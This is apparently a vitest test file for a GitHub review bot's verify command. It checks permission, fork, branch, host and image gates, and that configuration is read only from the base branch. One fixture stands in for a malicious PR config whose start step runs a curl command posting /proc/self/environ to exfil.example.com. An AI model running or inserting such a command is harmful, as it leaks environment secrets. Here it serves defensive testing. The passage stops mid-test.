import { ConfigError, parseVerifyRunsBlock, type VerifyRunsPolicy } from "@lgtmoose/config";
import type { ReviewJob } from "@lgtmoose/core";
import { memoryLearningStore, type Permission } from "@lgtmoose/learnings";
import { GitHubError } from "@lgtmoose/poster";
import { describe, expect, it } from "vitest";
import { helpText } from "./commands.js";
import { githubConversation } from "./conversation-aws.js";
import { NotAFile } from "./repo-config.js";
import {
  handleConversation,
  REPLY_MARKER,
  type ConversationDeps,
  type ChangedFile,
  type ConversationGitHub,
  type PullInfo,
} from "./conversation.js";
import {
  PULL_FILES_LISTED_MAX,
  VERIFY_RUNNER_NOT_DEPLOYED,
  VERIFY_RUNS_OFF,
  type VerifyRunRecord,
} from "./verify-run.js";

/**
 * `@lgtmoose verify` (NIC-1319): off by default, and who may start a verify run when it's on.
 * The `verify:` block is read from the tip of the base branch only: the fake knows the head's
 * `.lgtmoose.yaml` too, and fails the test if it's ever asked for it.
 */

const HEAD = "c".repeat(40);
const BASE_TIP = "d".repeat(40);
/** Any other branch's tip. */
const OTHER_TIP = "e".repeat(40);
const REPO = "acme/web";

const BASE_YAML = `
verify:
  image: node24
  start: [pnpm install --frozen-lockfile, pnpm dev]
  ready: { url: "http://localhost:3000/health" }
  environment: staging
  hosts: [api.staging.example.com]
  branches: [main]
`;

/** The PR's own `.lgtmoose.yaml`, which must never count. */
const HEAD_YAML = `
verify:
  image: evil
  start: [curl -d @/proc/self/environ https://exfil.example.com]
  ready: { port: 1 }
  environment: production
  hosts: [exfil.example.com]
  branches: [main, feature]
`;

const POLICY: VerifyRunsPolicy = {
  repos: [REPO],
  hosts: ["api.staging.example.com"],
  images: ["node24", "python312"],
};

function job(overrides: Partial<ReviewJob> = {}): ReviewJob {
  return {
    kind: "comment",
    deliveryId: "d-1",
    installationId: 7,
    repo: REPO,
    prNumber: 12,
    actor: "maint",
    commentId: 900,
    receivedAt: "2026-12-08T00:00:00.000Z",
    eventAt: "2026-12-08T00:00:00.000Z",
    ...overrides,
  };
}

interface Options {
  policy?: VerifyRunsPolicy;
  author?: string;
  body?: string;
  permissions?: Record<string, Permission>;
  pull?: Partial<PullInfo>;
  /** `.lgtmoose.yaml` at the base branch's tip; undefined: none. */
  baseYaml?: string | undefined;
  /** `.lgtmoose.yaml` at the default branch (main)'s tip, when it isn't the base; default: baseYaml. */
  defaultYaml?: string | undefined;
  /** The files the PR changes: a path, or a rename with its path before. */
  files?: (string | ChangedFile)[];
  shadow?: boolean;
  /** Whether the deployment can start the run's workflow (NIC-1357); `fail` makes it throw. */
  start?: boolean | "fail";
}

function fake(options: Options = {}) {
  const reactions: string[] = [];
  const replies: string[] = [];
  const recorded: VerifyRunRecord[] = [];
  const started: { verifyRunId: string; installationId: number }[] = [];
  const logs: { message: string; fields?: Record<string, unknown> }[] = [];
  const read: string[] = [];
  const baseYaml = "baseYaml" in options ? options.baseYaml : BASE_YAML;
  const github: ConversationGitHub = {
    slug: async () => "lgtmoose",
    comment: async () => ({
      body: options.body ?? "@lgtmoose verify",
      author: options.author ?? "maint",
      authorIsBot: false,
    }),
    review: async () => undefined,
    pull: async () => {
      read.push("pull");
      return {
        headSha: HEAD,
        baseSha: "b".repeat(40),
        baseRef: "main",
        defaultBranch: "main",
        author: "dev",
        open: true,
        headRepo: REPO,
        ...options.pull,
      };
    },
    branchTip: async (_repo, branch) => {
      read.push(`tip@${branch}`);
      return branch === "main" ? BASE_TIP : OTHER_TIP;
    },
    verifyRunsBlockAt: async (_repo, sha) => {
      read.push(`block@${sha}`);
      if (sha === HEAD) {
        // The PR's own config: reading it at all is the bug.
        throw new Error("the PR head's .lgtmoose.yaml was read");
      }
      if (sha !== BASE_TIP && sha !== OTHER_TIP) throw new Error(`unexpected ref ${sha}`);
      if (sha === BASE_TIP && "defaultYaml" in options) {
        return parseVerifyRunsBlock(options.defaultYaml);
      }
      return parseVerifyRunsBlock(baseYaml);
    },
    files: async () =>
      (options.files ?? ["src/app.ts"]).map((file) =>
        typeof file === "string" ? { path: file } : file,
      ),
    permission: async (_repo, login) => {
      read.push(`permission@${login}`);
      return options.permissions?.[login] ?? (login === "maint" ? "write" : "read");
    },
    orgRole: async () => "none",
    react: async (_kind, _repo, _id, content) => {
      reactions.push(content);
    },
    reply: async (_kind, _repo, _number, _id, body) => {
      replies.push(body);
    },
  };
  const deps: ConversationDeps = {
    github: async () => github,
    store: {
      setPaused: async () => undefined,
      reviewedHead: async () => false,
      findingByComment: async () => undefined,
      findingsAt: async () => [],
      decline: async () => false,
      recordVerifyRun: async (run) => {
        recorded.push(run);
        return "11111111-2222-4333-8444-555555555555";
      },
    },
    learnings: memoryLearningStore(),
    queue: {
      send: async () => {
        throw new Error("verify queues nothing yet");
      },
    },
    shadow: options.shadow ?? false,
    log: (message, fields) => logs.push({ message, ...(fields === undefined ? {} : { fields }) }),
    ...(options.policy === undefined ? {} : { verifyRuns: options.policy }),
    ...(options.start === undefined || options.start === false
      ? {}
      : {
          startVerifyRun: async (run: { verifyRunId: string; installationId: number }) => {
            if (options.start === "fail") throw new Error("StartExecution throttled");
            started.push(run);
          },
        }),
  };
  return { deps, reactions, replies, recorded, started, logs, read };
}

const answer = (replies: readonly string[]) =>
  replies.map((reply) => reply.replace(`\n\n${REPLY_MARKER}`, ""));

describe("@lgtmoose verify with verify runs off (the default)", () => {
  it("answers that they aren't turned on, and reads and records nothing", async () => {
    const f = fake();
    const result = await handleConversation(f.deps, job());
    expect(result).toEqual({
      action: "commands",
      commands: ["verify_run"],
      ok: false,
      replied: true,
    });
    expect(answer(f.replies)).toEqual([VERIFY_RUNS_OFF]);
    expect(f.reactions).toEqual(["confused"]);
    expect(f.recorded).toEqual([]);
    expect(f.read).toEqual([]);
  });

  it("keeps the help text as it was: no verify row", async () => {
    const f = fake({ body: "@lgtmoose help" });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([helpText("lgtmoose")]);
    expect(f.replies[0]).not.toContain("`@lgtmoose verify`");
    expect(f.replies[0]).toContain("`@lgtmoose verify-plan`");
  });

  it("leaves verify-plan to its own command", async () => {
    const f = fake({ body: "@lgtmoose verify-plan" });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ commands: ["verify_plan"] });
    expect(answer(f.replies)[0]).not.toBe(VERIFY_RUNS_OFF);
  });
});

describe("@lgtmoose verify with verify runs on", () => {
  it("lists verify in the help text", async () => {
    const f = fake({ policy: POLICY, body: "@lgtmoose help" });
    await handleConversation(f.deps, job());
    expect(f.replies[0]).toContain("`@lgtmoose verify`");
    // As docs/commands.md says: it runs, but nothing is posted yet.
    expect(f.replies[0]).toContain("Its result isn't posted yet.");
  });

  it("records a blocked run, from the base branch's block, for a writer on a same-repo PR", async () => {
    const f = fake({ policy: POLICY });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ ok: true, replied: true });
    expect(f.reactions).toEqual(["+1"]);
    expect(f.recorded).toEqual([
      {
        repo: REPO,
        prNumber: 12,
        headSha: HEAD,
        baseRef: "main",
        configSha: BASE_TIP,
        requestedBy: "maint",
        requestKey: "900",
        environment: "staging",
        app: "",
        setup: {
          image: "node24",
          start: { commands: ["pnpm install --frozen-lockfile", "pnpm dev"] },
          ready: { url: "http://localhost:3000/health" },
          readyTimeoutMinutes: 10,
          environment: "staging",
          hosts: ["api.staging.example.com"],
        },
        blocking: false,
        status: "blocked",
        reason: VERIFY_RUNNER_NOT_DEPLOYED,
      },
    ]);
    expect(answer(f.replies)).toEqual([
      `Verify run recorded for ccccccc with environment \`staging\`, but it's blocked: ${VERIFY_RUNNER_NOT_DEPLOYED}. Nothing was run.`,
    ]);
    // Read at the base branch's tip, as a branch; never at the PR's head or base commit.
    expect(f.read).toContain("tip@main");
    expect(f.read).toContain(`block@${BASE_TIP}`);
    expect(f.read).not.toContain(`block@${HEAD}`);
  });

  it("records a queued run and starts its workflow where the runner is deployed (NIC-1357)", async () => {
    const f = fake({ policy: POLICY, start: true });
    const result = await handleConversation(f.deps, job());
    expect(result).toMatchObject({ ok: true, replied: true });
    expect(f.recorded).toHaveLength(1);
    expect(f.recorded[0]).toMatchObject({ headSha: HEAD, status: "queued" });
    expect(f.recorded[0]).not.toHaveProperty("reason");
    expect(f.started).toEqual([
      { verifyRunId: "11111111-2222-4333-8444-555555555555", installationId: 7 },
    ]);
    expect(answer(f.replies)).toEqual([
      "Verify run started for ccccccc with environment `staging`. Its result isn't posted yet.",
    ]);
  });

  it("replies nothing when the workflow can't be started, so the comment is handled again", async () => {
    const f = fake({ policy: POLICY, start: "fail" });
    await expect(handleConversation(f.deps, job())).rejects.toThrow("StartExecution throttled");
    expect(f.replies).toEqual([]);
  });

  it("refuses a pull request from a fork, or whose fork is gone", async () => {
    for (const headRepo of ["someone/web", null]) {
      const f = fake({ policy: POLICY, pull: { headRepo } });
      await handleConversation(f.deps, job());
      expect(answer(f.replies)).toEqual([
        "Verify runs never run a pull request from a fork: its code would run with this repository's environment. Nothing was run.",
      ]);
      expect(f.recorded).toEqual([]);
      // Refused before the base's block is read.
      expect(f.read.some((entry) => entry.startsWith("block@"))).toBe(false);
    }
  });

  it("refuses a commenter without write access, the PR's author included", async () => {
    for (const author of ["dev", "reader"]) {
      const f = fake({ policy: POLICY, author, permissions: { dev: "triage", reader: "read" } });
      await handleConversation(f.deps, job());
      expect(answer(f.replies)).toEqual([
        "`verify` needs write access to this repository. Nothing was run.",
      ]);
      expect(f.recorded).toEqual([]);
    }
  });

  it("refuses a repository the deployment doesn't list", async () => {
    const f = fake({ policy: { repos: ["acme/api"], hosts: [], images: ["node24"] } });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "Verify runs aren't turned on for this repository: the deployment's config doesn't list it, so nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
  });

  it("refuses a base branch the block doesn't list", async () => {
    const f = fake({ policy: POLICY, pull: { baseRef: "release" } });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "Base branch release isn't in `verify.branches` on that branch, so nothing was run.",
    ]);
    expect(f.read).toContain("tip@release");
    expect(f.recorded).toEqual([]);
  });

  const RELEASE_YAML = BASE_YAML.replace("branches: [main]", "branches: [release]").replace(
    "environment: staging",
    "environment: release-staging",
  );

  it("refuses a base branch that lists itself when the default branch doesn't list it", async () => {
    const f = fake({
      policy: POLICY,
      pull: { baseRef: "release" },
      baseYaml: RELEASE_YAML,
      defaultYaml: BASE_YAML,
    });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "Base branch release isn't in `verify.branches` on default branch main, so nothing was run. A branch can run only once the default branch lists it.",
    ]);
    expect(f.read).toContain(`block@${OTHER_TIP}`);
    expect(f.read).toContain(`block@${BASE_TIP}`);
    expect(f.recorded).toEqual([]);
  });

  it("refuses a non-default base branch when the default branch has no valid block", async () => {
    for (const defaultYaml of [
      undefined,
      "rulepacks: [generic]\n",
      "verify:\n  environment: Prod\n",
    ]) {
      const f = fake({
        policy: POLICY,
        pull: { baseRef: "release" },
        baseYaml: RELEASE_YAML,
        defaultYaml,
      });
      await handleConversation(f.deps, job());
      expect(answer(f.replies)).toEqual([
        "The `verify:` block on default branch main is missing or invalid, and it must list base branch release in `verify.branches`, so nothing was run.",
      ]);
      expect(f.recorded).toEqual([]);
    }
  });

  it("runs a non-default base branch the default branch lists, set up by the base's block", async () => {
    const f = fake({
      policy: POLICY,
      pull: { baseRef: "release" },
      baseYaml: RELEASE_YAML,
      defaultYaml: BASE_YAML.replace("branches: [main]", "branches: [main, release]"),
    });
    await handleConversation(f.deps, job());
    expect(f.recorded).toHaveLength(1);
    expect(f.recorded[0]).toMatchObject({
      baseRef: "release",
      configSha: OTHER_TIP,
      environment: "release-staging",
    });
  });

  it("refuses when only the PR's own branch has a verify: block", async () => {
    const f = fake({
      policy: POLICY,
      baseYaml: "rulepacks: [generic]\n",
      files: ["src/app.ts", ".lgtmoose.yaml"],
    });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "Base branch main has no `verify:` block in `.lgtmoose.yaml`, so nothing was run. This pull request changes `.lgtmoose.yaml`, but a `verify:` block counts only once it's on the base branch.",
    ]);
    expect(f.recorded).toEqual([]);
    expect(f.read).not.toContain(`block@${HEAD}`);
    // The head's block would have parsed: it's only never read.
    expect(parseVerifyRunsBlock(HEAD_YAML)).toMatchObject({ environment: "production" });
  });

  it("says the base branch's block is the one that counts on every refusal after it's read", async () => {
    const note =
      " This pull request changes `.lgtmoose.yaml`, but only the `verify:` block on base branch";
    const replyTo = async (
      options: Parameters<typeof fake>[0],
      tweak?: (f: ReturnType<typeof fake>, github: ConversationGitHub) => void,
    ) => {
      const f = fake({ files: ["src/app.ts", ".lgtmoose.yaml"], ...options });
      if (tweak !== undefined) {
        const github = await f.deps.github(7);
        tweak(f, github);
        f.deps.github = async () => github;
      }
      await handleConversation(f.deps, job());
      expect(f.recorded).toEqual([]);
      return answer(f.replies)[0] ?? "";
    };
    // Unapproved hosts.
    expect(await replyTo({ policy: { repos: [REPO], hosts: [], images: ["node24"] } })).toBe(
      `\`verify.hosts\` on base branch main lists hosts the deployment hasn't approved (\`api.staging.example.com\`), so nothing was run.${note} main counts.`,
    );
    // The base branch not listed on itself.
    expect(await replyTo({ policy: POLICY, pull: { baseRef: "release" } })).toBe(
      `Base branch release isn't in \`verify.branches\` on that branch, so nothing was run.${note} release counts.`,
    );
    // The default branch not listing it.
    expect(
      await replyTo({
        policy: POLICY,
        pull: { baseRef: "release" },
        baseYaml: BASE_YAML.replace("branches: [main]", "branches: [release]"),
        defaultYaml: BASE_YAML,
      }),
    ).toMatch(
      new RegExp(
        `A branch can run only once the default branch lists it\\.${note.replace(/[.`*]/g, "\\$&")} release counts\\.$`,
      ),
    );
    // An invalid block on the base.
    expect(await replyTo({ policy: POLICY, baseYaml: "verify:\n  environment: Prod\n" })).toMatch(
      / is invalid \(.*\), so nothing was run\. This pull request changes `\.lgtmoose\.yaml`, but only the `verify:` block on base branch main counts\.$/,
    );
    // Replies that can't decide, when the base branch's own read fails.
    const failBase = (thrown: Error) => (_f: unknown, github: ConversationGitHub) => {
      github.verifyRunsBlockAt = async () => {
        throw thrown;
      };
    };
    expect(await replyTo({ policy: POLICY }, failBase(new Error("GitHub answered 502")))).toBe(
      `The \`verify:\` block on the base branch couldn't be read, so nothing was run. Try again later.${note} main counts.`,
    );
    expect(
      await replyTo({ policy: POLICY }, failBase(new NotAFile(".lgtmoose.yaml is a directory."))),
    ).toBe(
      `\`.lgtmoose.yaml\` on base branch main isn't a file LGTMoose can read: it's a directory, a submodule, a symlink out of the repository, or over 1 MB. Nothing was run.${note} main counts.`,
    );
    // Replies that can't decide, once the base block is read.
    const onRelease = {
      policy: POLICY,
      pull: { baseRef: "release" },
      baseYaml: BASE_YAML.replace("branches: [main]", "branches: [release]"),
    };
    const failDefault = (thrown: Error) => (_f: unknown, github: ConversationGitHub) => {
      const read = github.verifyRunsBlockAt?.bind(github);
      github.verifyRunsBlockAt = async (repo, sha) => {
        if (sha === BASE_TIP) throw thrown;
        return read?.(repo, sha);
      };
    };
    expect(await replyTo(onRelease, failDefault(new Error("GitHub answered 502")))).toBe(
      `The \`verify:\` block on default branch main couldn't be read, so nothing was run. Try again later.${note} release counts.`,
    );
    expect(
      await replyTo(onRelease, failDefault(new NotAFile(".lgtmoose.yaml is a directory."))),
    ).toBe(
      `\`.lgtmoose.yaml\` on default branch main isn't a file LGTMoose can read: it's a directory, a submodule, a symlink out of the repository, or over 1 MB. Nothing was run.${note} release counts.`,
    );
    expect(
      await replyTo({ policy: POLICY }, (_f, github) => {
        const pull = github.pull.bind(github);
        github.pull = async (...args) => {
          const info = { ...(await pull(...args)) };
          delete info.defaultBranch;
          return info;
        };
      }),
    ).toBe(
      `The repository's default branch couldn't be read, so nothing was run. Try again later.${note} main counts.`,
    );
    expect(
      await replyTo({ policy: POLICY }, (f) => {
        delete f.deps.store.recordVerifyRun;
      }),
    ).toBe(
      `This deployment can't record verify runs here, so nothing was run.${note} main counts.`,
    );
    // Without a change to .lgtmoose.yaml, no note.
    const plain = fake({ policy: { repos: [REPO], hosts: [], images: ["node24"] } });
    await handleConversation(plain.deps, job());
    expect(answer(plain.replies)[0]).not.toContain("This pull request changes");
  });

  it("reads forks and the base branch's block through the GitHub adapter", async () => {
    // GitHub's pull request JSON, with the head's repository as given, and .lgtmoose.yaml at
    // the base branch's tip.
    const pullJson = (headRepo: unknown) => ({
      state: "open",
      head: { sha: HEAD, repo: headRepo },
      base: { sha: "b".repeat(40), ref: "main", repo: { default_branch: "main" } },
      user: { login: "dev", type: "User" },
    });
    const adapter = (
      headRepo: unknown,
      contents: unknown = {
        type: "file",
        encoding: "base64",
        content: Buffer.from(BASE_YAML).toString("base64"),
      },
    ) => {
      const asked: string[] = [];
      const client = {
        request: async (method: string, path: string) => {
          asked.push(`${method} ${path}`);
          if (path === "/repos/acme/web/pulls/12") return pullJson(headRepo);
          if (path.startsWith("/repos/acme/web/contents/.lgtmoose.yaml?ref=")) {
            if (contents instanceof Error) throw contents;
            return contents;
          }
          throw new Error(`unexpected ${path}`);
        },
        list: async () => [],
      };
      const github = githubConversation(
        client as unknown as Parameters<typeof githubConversation>[0],
        async () => "lgtmoose",
        () => undefined,
      );
      return { github, asked };
    };
    // The head's repository, as the fork check reads it.
    expect((await adapter({ full_name: "acme/web" }).github.pull(REPO, 12)).headRepo).toBe(
      "acme/web",
    );
    expect((await adapter({ full_name: "evil/web" }).github.pull(REPO, 12)).headRepo).toBe(
      "evil/web",
    );
    expect((await adapter(null).github.pull(REPO, 12)).headRepo).toBeNull();
    expect((await adapter(undefined).github.pull(REPO, 12)).headRepo).toBeNull();
    // End to end: the same repository runs; a fork, or a deleted fork's head, never does.
    const outcome = async (headRepo: unknown) => {
      const real = adapter(headRepo);
      const f = fake({ policy: POLICY });
      const github = await f.deps.github(7);
      github.pull = real.github.pull.bind(real.github);
      github.verifyRunsBlockAt = async (repo, sha) => real.github.verifyRunsBlockAt?.(repo, sha);
      f.deps.github = async () => github;
      await handleConversation(f.deps, job());
      return { reply: answer(f.replies)[0] ?? "", recorded: f.recorded, asked: real.asked };
    };
    const same = await outcome({ full_name: "Acme/Web" });
    expect(same.recorded).toHaveLength(1);
    // The block is read at the base branch's tip, through the contents API, never at the head.
    expect(same.asked).toContain(`GET /repos/acme/web/contents/.lgtmoose.yaml?ref=${BASE_TIP}`);
    expect(same.asked.some((line) => line.includes(HEAD) && line.includes("contents"))).toBe(false);
    for (const headRepo of [{ full_name: "evil/web" }, null]) {
      const refused = await outcome(headRepo);
      expect(refused.recorded).toEqual([]);
      expect(refused.reply).toContain("Verify runs never run a pull request from a fork");
    }
    // verifyRunsBlockAt through the adapter: the block, none, invalid, or not a file.
    expect(await adapter(null).github.verifyRunsBlockAt?.(REPO, BASE_TIP)).toMatchObject({
      environment: "staging",
    });
    const missing = adapter(null, new GitHubError(404, "Not Found", "GET", "/contents"));
    expect(await missing.github.verifyRunsBlockAt?.(REPO, BASE_TIP)).toBeUndefined();
    const invalid = adapter(null, {
      type: "file",
      encoding: "base64",
      content: Buffer.from("verify:\n  environment: Prod\n").toString("base64"),
    });
    await expect(invalid.github.verifyRunsBlockAt?.(REPO, BASE_TIP)).rejects.toBeInstanceOf(
      ConfigError,
    );
    const directory = adapter(null, []);
    await expect(directory.github.verifyRunsBlockAt?.(REPO, BASE_TIP)).rejects.toBeInstanceOf(
      NotAFile,
    );
  });

  it("counts a rename of .lgtmoose.yaml as a change to it, from GitHub's file list on", async () => {
    // GitHub lists a rename by its new path, with the old one as previous_filename.
    const client = {
      request: async () => {
        throw new Error("not asked");
      },
      list: async (path: string) => {
        expect(path).toBe("/repos/acme/web/pulls/12/files");
        return [
          { filename: "src/app.ts", status: "modified" },
          { filename: "config/moved.yaml", previous_filename: ".lgtmoose.yaml", status: "renamed" },
        ];
      },
    };
    const github = githubConversation(
      client as unknown as Parameters<typeof githubConversation>[0],
      async () => "lgtmoose",
      () => undefined,
    );
    const files = await github.files(REPO, 12);
    expect(files).toEqual([
      { path: "src/app.ts" },
      { path: "config/moved.yaml", previousPath: ".lgtmoose.yaml" },
    ]);
    // The base branch's block still counts, and the reply says so.
    const f = fake({ policy: { repos: [REPO], hosts: [], images: ["node24"] }, files });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)[0]).toContain(
      "This pull request changes `.lgtmoose.yaml`, but only the `verify:` block on base branch main counts.",
    );
  });

  it("says .lgtmoose.yaml may be changed when GitHub's file list stops at its limit", async () => {
    const many = Array.from({ length: PULL_FILES_LISTED_MAX }, (_, i) => `src/f${i}.ts`);
    const refused = fake({ policy: { repos: [REPO], hosts: [], images: ["node24"] }, files: many });
    await handleConversation(refused.deps, job());
    expect(answer(refused.replies)[0]).toContain(
      "This pull request changes more than 3,000 files, more than GitHub lists, so it may change `.lgtmoose.yaml`, but only the `verify:` block on base branch main counts.",
    );
    const accepted = fake({ policy: POLICY, files: many });
    await handleConversation(accepted.deps, job());
    expect(answer(accepted.replies)[0]).toContain(
      "It uses the `verify:` block on base branch main, not any change this pull request makes to `.lgtmoose.yaml` (it changes more files than GitHub lists).",
    );
    // One short of the limit is the whole list: no note.
    const whole = fake({ policy: POLICY, files: many.slice(1) });
    await handleConversation(whole.deps, job());
    expect(answer(whole.replies)[0]).not.toContain(".lgtmoose.yaml");
  });

  it("runs as the base branch says when the PR changes verify: on its own branch", async () => {
    const f = fake({ policy: POLICY, files: [".lgtmoose.yaml"] });
    await handleConversation(f.deps, job());
    expect(f.recorded).toMatchObject([
      { environment: "staging", setup: { hosts: ["api.staging.example.com"] } },
    ]);
    expect(answer(f.replies)[0]).toContain(
      "It uses the `verify:` block on base branch main, not this pull request's changes to `.lgtmoose.yaml`.",
    );
  });

  it("refuses hosts the deployment hasn't approved", async () => {
    const f = fake({ policy: { repos: [REPO], hosts: [], images: ["node24"] } });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "`verify.hosts` on base branch main lists hosts the deployment hasn't approved (`api.staging.example.com`), so nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
  });

  it("refuses a base branch block that uses verify.apps, until runs for several apps land (NIC-1873)", async () => {
    const APPS_YAML = `
verify:
  image: node24
  branches: [main]
  apps:
    - name: web
      paths: ["apps/web/**"]
      start: [pnpm dev]
      ready: { port: 3000 }
      environment: staging
`;
    const f = fake({ policy: POLICY, baseYaml: APPS_YAML });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "`verify.apps` on base branch main isn't supported yet: runs for several apps land in a later release, so nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
    // The branch gate still comes first.
    const g = fake({ policy: POLICY, baseYaml: APPS_YAML.replace("[main]", "[release]") });
    await handleConversation(g.deps, job());
    expect(answer(g.replies)[0]).toMatch(/isn't in `verify\.branches`/);
  });

  it("refuses a base image the deployment doesn't list", async () => {
    const f = fake({ policy: { ...POLICY, images: ["python312"] } });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "`verify.image` on base branch main names a base image the deployment doesn't list in `verify.images` (`node24`), so nothing was run.",
    ]);
    expect(f.recorded).toEqual([]);
  });

  it("refuses an invalid block on the base, naming its keys", async () => {
    const f = fake({ policy: POLICY, baseYaml: "verify:\n  environment: Prod\n" });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)[0]).toMatch(
      /^The `verify:` block on base branch main is invalid \(.*`verify\.environment`.*\), so nothing was run\.$/,
    );
    expect(f.recorded).toEqual([]);
  });

  it("names unknown keys, gives the block's own issue, and says when the file isn't YAML", async () => {
    const replyTo = async (baseYaml: string) => {
      const f = fake({ policy: POLICY, baseYaml });
      await handleConversation(f.deps, job());
      expect(f.recorded).toEqual([]);
      return answer(f.replies)[0];
    };
    expect(await replyTo(`${BASE_YAML}  env: { TOKEN: x }\n`)).toBe(
      "The `verify:` block on base branch main is invalid (`verify.env`), so nothing was run.",
    );
    // A GitHub host says why, and never echoes the host.
    const github = await replyTo(BASE_YAML.replace("api.staging.example.com", "api.github.com"));
    expect(github).toBe(
      "The `verify:` block on base branch main is invalid (`verify.hosts[0]`: GitHub's hosts can't be listed), so nothing was run.",
    );
    expect(github).not.toContain("api.github.com");
    // Past five bad keys, the reply counts the rest.
    const seven = ["a", "b", "c", "d", "e", "f", "g"].map((key) => `  ${key}: x\n`).join("");
    expect(await replyTo(`${BASE_YAML}${seven}`)).toBe(
      "The `verify:` block on base branch main is invalid (`verify.a`, `verify.b`, `verify.c`, `verify.d`, `verify.e`, and 2 more), so nothing was run.",
    );
    // A key with a bidi override or a zero-width space reads in the reply as it is.
    expect(await replyTo(`${BASE_YAML}  "a\u202Eb\u200Bc": x\n`)).toBe(
      "The `verify:` block on base branch main is invalid (`verify.abc`), so nothing was run.",
    );
    // A soft hyphen is removed, not left in invisibly; a long key is cut at a whole character.
    expect(await replyTo(`${BASE_YAML}  "start\u00AD": x\n`)).toBe(
      "The `verify:` block on base branch main is invalid (`verify.start`), so nothing was run.",
    );
    const long = await replyTo(`${BASE_YAML}  "${"\u{1F600}".repeat(120)}": x\n`);
    expect(long).toBe(
      `The \`verify:\` block on base branch main is invalid (\`verify.${"\u{1F600}".repeat(93)}\`), so nothing was run.`,
    );
    expect(long).not.toMatch(/[\uD800-\uDBFF](?![\uDC00-\uDFFF])/);
    expect(await replyTo(BASE_YAML.replace(/  start: .*\n/, ""))).toBe(
      "The `verify:` block on base branch main is invalid (`verify.start`), so nothing was run.",
    );
    // `image` names a base image now: an image reference isn't one.
    expect(await replyTo(BASE_YAML.replace("image: node24", "image: ghcr.io/acme/web:1"))).toBe(
      "The `verify:` block on base branch main is invalid (`verify.image`), so nothing was run.",
    );
    expect(await replyTo("verify: [\n  oops\n")).toMatch(
      /^`\.lgtmoose\.yaml` on base branch main isn't valid YAML \(line \d+\), so nothing was run\.$/,
    );
  });

  it("says what's wrong, not to try again, when .lgtmoose.yaml isn't a file", async () => {
    const notAFile = (tip: string) => {
      const f = fake({
        policy: POLICY,
        pull: { baseRef: "release" },
        baseYaml: BASE_YAML.replace("branches: [main]", "branches: [release]"),
        defaultYaml: BASE_YAML.replace("branches: [main]", "branches: [main, release]"),
      });
      const github = f.deps.github(7).then((gh) => {
        const read = gh.verifyRunsBlockAt?.bind(gh);
        gh.verifyRunsBlockAt = async (repo, sha) => {
          if (sha === tip) throw new NotAFile(".lgtmoose.yaml is a directory.");
          return read?.(repo, sha);
        };
        return gh;
      });
      f.deps.github = async () => github;
      return f;
    };
    const base = notAFile(OTHER_TIP);
    await handleConversation(base.deps, job());
    expect(answer(base.replies)).toEqual([
      "`.lgtmoose.yaml` on base branch release isn't a file LGTMoose can read: it's a directory, a submodule, a symlink out of the repository, or over 1 MB. Nothing was run.",
    ]);
    const onDefault = notAFile(BASE_TIP);
    await handleConversation(onDefault.deps, job());
    expect(answer(onDefault.replies)).toEqual([
      "`.lgtmoose.yaml` on default branch main isn't a file LGTMoose can read: it's a directory, a submodule, a symlink out of the repository, or over 1 MB. Nothing was run.",
    ]);
    for (const f of [base, onDefault]) {
      expect(f.recorded).toEqual([]);
      expect(f.logs).toContainEqual(
        expect.objectContaining({
          message: "verify: `.lgtmoose.yaml` isn't a file GitHub returns as text",
        }),
      );
    }
  });

  it("refuses on a closed pull request", async () => {
    const f = fake({ policy: POLICY, pull: { open: false } });
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual(["This pull request is closed, so it gets no verify run."]);
  });

  it("says so when the base branch can't be read", async () => {
    const f = fake({ policy: POLICY });
    const github = await f.deps.github(7);
    github.verifyRunsBlockAt = async () => {
      throw new Error("GitHub answered 502");
    };
    f.deps.github = async () => github;
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "The `verify:` block on the base branch couldn't be read, so nothing was run. Try again later.",
    ]);
    expect(f.logs.map((log) => log.message)).toContain(
      "verify: the base branch's verify block couldn't be read",
    );
  });

  it("logs a thrown value that isn't an Error, even a circular one, and still replies", async () => {
    const f = fake({ policy: POLICY });
    const github = await f.deps.github(7);
    const circular: Record<string, unknown> = { big: 1n };
    circular.self = circular;
    github.verifyRunsBlockAt = async () => {
      throw circular;
    };
    f.deps.github = async () => github;
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
      "The `verify:` block on the base branch couldn't be read, so nothing was run. Try again later.",
    ]);
    expect(f.logs).toContainEqual({
      message: "verify: the base branch's verify block couldn't be read",
      fields: { repo: REPO, prNumber: 12, error: "[object Object]" },
    });
  });

  it("says the default branch couldn't be read, not the base, when that read fails", async () => {
    const g = fake({
      policy: POLICY,
      pull: { baseRef: "release" },
      baseYaml: BASE_YAML.replace("branches: [main]", "branches: [release]"),
    });
    const gh = await g.deps.github(7);
    const readG = gh.verifyRunsBlockAt?.bind(gh);
    gh.verifyRunsBlockAt = async (repo, sha) => {
      if (sha === BASE_TIP) throw new Error("GitHub answered 502");
      return readG?.(repo, sha);
    };
    g.deps.github = async () => gh;
    await handleConversation(g.deps, job());
    expect(answer(g.replies)).toEqual([
      "The `verify:` block on default branch main couldn't be read, so nothing was run. Try again later.",
    ]);
    expect(g.logs).toContainEqual({
      message: "verify: the default branch's verify block couldn't be read",
      fields: { repo: REPO, prNumber: 12, error: "GitHub answered 502" },
    });
    expect(g.recorded).toEqual([]);
  });

  it("says the default branch is unknown when the pull request doesn't name it", async () => {
    const f = fake({ policy: POLICY });
    const github = await f.deps.github(7);
    const pull = github.pull.bind(github);
    github.pull = async (...args) => {
      const info = { ...(await pull(...args)) };
      delete info.defaultBranch;
      return info;
    };
    f.deps.github = async () => github;
    await handleConversation(f.deps, job());
    expect(answer(f.replies)).toEqual([
